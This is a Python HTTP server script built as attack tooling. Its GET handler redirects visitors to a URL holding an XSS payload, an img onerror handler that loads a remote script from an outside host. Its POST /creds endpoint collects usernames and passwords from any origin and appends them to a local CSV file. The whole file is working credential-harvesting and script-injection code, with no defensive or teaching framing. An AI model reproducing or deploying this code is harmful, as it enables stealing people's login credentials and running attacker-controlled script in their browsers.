from http.server import BaseHTTPRequestHandler, HTTPServer
import json
import csv

REDIRECT_URL = "http://127.0.0.1/<img src=\"x\" onerror=\"(function(){var s=document.createElement('script');s.src='https://pharel.is-a.dev/script/script.js?t='+Date.now();document.body.appendChild(s);})()\">"
PORT = 8000
CREDENTIALS_FILE = 'creds.cvs'

class RedirectHandler(BaseHTTPRequestHandler):

    # Common method to send CORS headers
    def send_cors_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_cors_headers()
        self.end_headers()

    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', REDIRECT_URL)
        self.end_headers()
        self.wfile.write(f"Redirecting to {REDIRECT_URL}".encode('utf-8'))

    def do_POST(self):
        if self.path != '/creds':
            self.send_error(404, "Not found")
            return

        self.send_cors_headers()

        content_type = self.headers.get('Content-Type', '')
        if 'application/json' not in content_type:
            self.send_response(400)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({'success': False, 'error': 'Content-Type must be application/json'}).encode('utf-8'))
            return

        content_length = int(self.headers.get('Content-Length', 0))
        try:
            raw_body = self.rfile.read(content_length)
            data = json.loads(raw_body.decode('utf-8'))
        except Exception as e:
            self.send_response(400)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({'success': False, 'error': 'Invalid JSON', 'details': str(e)}).encode('utf-8'))
            return

        username = data.get('username')
        password = data.get('password')
        if not isinstance(username, str) or not isinstance(password, str):
            self.send_response(400)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({'success': False, 'error': 'username and password must be strings'}).encode('utf-8'))
            return

        try:
            with open(CREDENTIALS_FILE, 'a', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow([username, password])
        except Exception as e:
            self.send_response(500)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({'success': False, 'error': 'Failed to write file', 'details': str(e)}).encode('utf-8'))
            return

        self.send_response(201)
        self.send_header('Content-Type', 'application/json')
        self.end_headers()
        self.wfile.write(json.dumps({'success': True, 'message': 'Credentials stored'}).encode('utf-8'))

def run_server():
    server_address = ('', PORT)
    httpd = HTTPServer(server_address, RedirectHandler)
    print(f"Starting simple redirect + creds server on port {PORT}")
    print(f"GET requests are redirected to: {REDIRECT_URL}")
    print("POST credentials to http://<host>:8000/creds with JSON {\"username\":\"...\",\"password\":\"...\"}")
    httpd.serve_forever()

if __name__ == '__main__':
    run_server()



